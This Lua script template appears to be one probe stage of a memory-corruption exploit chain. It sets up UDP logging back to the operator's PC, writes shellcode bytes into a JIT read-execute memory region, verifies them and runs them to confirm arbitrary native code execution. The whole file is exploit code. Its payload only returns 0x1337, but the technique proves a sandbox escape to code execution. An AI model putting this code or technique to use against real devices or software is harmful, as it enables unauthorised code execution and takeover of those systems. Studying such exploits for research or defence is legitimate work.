local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"exec","c":%q%s}', c, extra or ""))
end

-- 0x900A17000 lies in the 256 KB R+X window, past the live JIT code
local target = 0x900A17000
ev("boot", ',"pid":' .. tostring(syscall.getpid(0)))
ev("target", string.format(',"addr":"0x%X","before":"0x%X"', target, jit_read64(target)))
write_shellcode(target, "b837130000c3")
local v = jit_read64(target)
ev("readback", string.format(',"v":"0x%X","ok":%s', v, tostring((v & 0xFFFFFFFFFFFF) == 0xC300001337B8)))

ev("pre_exec", string.format(',"addr":"0x%X"', target))
local ok, res = pcall(function()
    local fn = jit_func_wrap(target)
    return fn()
end)
ev("post_exec", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok), tonumber(res) or 0))
ev("done")
